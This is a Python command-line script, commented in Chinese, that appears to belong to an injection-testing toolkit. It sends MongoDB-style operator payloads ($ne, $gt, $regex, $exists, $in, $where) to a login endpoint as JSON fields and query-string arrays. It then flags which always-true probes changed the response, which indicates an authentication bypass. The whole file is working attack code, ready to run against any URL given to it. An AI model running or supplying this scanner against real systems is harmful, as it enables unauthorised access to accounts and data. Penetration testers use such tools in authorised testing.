#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
NoSQL 注入探测 —— 登录框绕不过去，可能它压根不是 SQL
------------------------------------------------------------------
MongoDB 这类库把"查询"当日志对象传，于是传 {"$ne":null} 就等于
"用户名不等于 null" —— 恒真，直接绕过。
两种投递方式：JSON 体（最常用）、查询串的数组写法 user[$ne]=x。
"""
import argparse, json, urllib.parse

# 恒真型 payload：让条件永远成立
PROBES = [
    ("$ne 非空", {"$ne": None}),
    ("$gt 空串", {"$gt": ""}),
    ("$regex 全匹配", {"$regex": ".*"}),
    ("$exists", {"$exists": True}),
    ("$in 全量", {"$in": [None, "", "admin"]}),
    ("$where 恒真", None),   # 单独处理，$where 是字符串
]

def deep_set(obj, path, val):
    ks = path.split(".")
    cur = obj
    for k in ks[:-1]:
        cur = cur[k]
    cur[ks[-1]] = val

def main():
    ap = argparse.ArgumentParser(
        description="NoSQL 注入探测：把操作符塞进 JSON 字段或查询串，看能不能绕过。",
        epilog="例：python 09_nosqli/nosql_probe.py --url http://t/api/login --json '{\"username\":\"admin\",\"password\":\"x\"}' --field username")
    ap.add_argument("--url", required=True, help="接口地址")
    ap.add_argument("--file", help="JSON 样本文件；不给就用 --json")
    ap.add_argument("--json", dest="json_text", help="JSON 请求体字符串")
    ap.add_argument("--field", default="username", help="要注入的字段，默认 username")
    ap.add_argument("--style", choices=["json", "param", "both"], default="both",
                    help="投递方式：json 体 / 查询串数组 / 两个都试（默认）")
    ap.add_argument("--param", help="param 方式下的参数名，默认同 --field")
    ap.add_argument("-H", "--header", action="append", help="请求头 'K: V'")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--proxy", help="代理")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json-out", action="store_true", dest="json_out", help="以 JSON 输出")
    a = ap.parse_args()

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    rows, out = [], []
    base_body = None
    if a.file:
        with open(a.file, "r", encoding="utf-8") as f:
            base_body = json.load(f)
    elif a.json_text:
        base_body = json.loads(a.json_text)
    else:
        base_body = {a.field: "admin"}

    hd_json = dict(hd)
    hd_json.setdefault("Content-Type", "application/json")
    r0 = http(a.url, method="POST", data=json.dumps(base_body), headers=hd_json,
              proxy=a.proxy, timeout=a.timeout)
    if r0.status == 0:
        die("原始请求失败，先确认接口活着")
    info("原始：状态 %s 长度 %d" % (r0.status, r0.length))
    rows.append(["原始", "-", r0.status, r0.length, "-"])
    zero = r0.text or ""

    def check(name, style, r):
        if r.status == 0:
            rows.append([name, style, "失败", "-", "-"])
            return
        # 404/405 说明探针根本没送到处理逻辑（接口不支持这种投递方式），不算"有反应"
        if r.status in (404, 405, 501):
            rows.append([name, style, r.status, r.length, "接口不支持这种方式"])
            return
        d = r.length - r0.length
        text = r.text or ""
        if guess_dbms(text):
            verdict = "报错回显"      # 服务端当 SQL 处理了，说明不是纯 NoSQL
        elif sim(zero, text) < 0.99 or abs(d) > 10:
            verdict = "响应变了"      # 可能是绕过成功
        else:
            verdict = "没变"
        rows.append([name, style, r.status, "%d (%+d)" % (r.length, d), verdict])
        if verdict != "没变":
            out.append({"probe": name, "style": style, "status": r.status,
                        "length": r.length, "delta": d, "verdict": verdict})

    for name, op in PROBES:
        if a.style in ("json", "both"):
            b = json.loads(json.dumps(base_body))
            val = {"$where": "1==1"} if op is None else op
            deep_set(b, a.field, val)
            check(name, "json", http(a.url, method="POST", data=json.dumps(b),
                                     headers=hd_json, proxy=a.proxy, timeout=a.timeout))
        if a.style in ("param", "both"):
            # 老式 PHP/Express 会把 user[$ne]=x 解成对象
            q = urllib.parse.urlencode({(a.param or a.field) + "[$ne]": "x"})
            check(name, "param", http(a.url + ("&" if "?" in a.url else "?") + q,
                                      method="GET", headers=hd, proxy=a.proxy, timeout=a.timeout))

    print()
    table(rows, ["探针", "方式", "状态", "长度", "结论"])
    print()
    bypass = [o for o in out if o["verdict"] == "响应变了"]
    errs = [o for o in out if o["verdict"] == "报错回显"]
    if bypass:
        ok("%d 条探针真的改了响应 —— 大概率 NoSQL 注入，先从这几条继续：%s" % (
            len(bypass), ", ".join(o["probe"] for o in bypass)))
        if any("$where" in o["probe"] for o in bypass):
            warn("$where 生效说明服务端把字符串丢给 JS 引擎执行，危害更大")
    if errs:
        warn("%d 条探针触发了 SQL 报错（%s）—— 服务端其实在拼 SQL，回去走 01~05 的普通注入" % (
            len(errs), ", ".join(o["probe"] for o in errs)))
    if not bypass and not errs:
        warn("全部没反应。确认字段名对吗；如果对，说明这个接口过滤很严")
    if a.json_out:
        json_out({"url": a.url, "baseline": {"status": r0.status, "length": r0.length},
                  "hits": out})

if __name__ == "__main__":
    main()
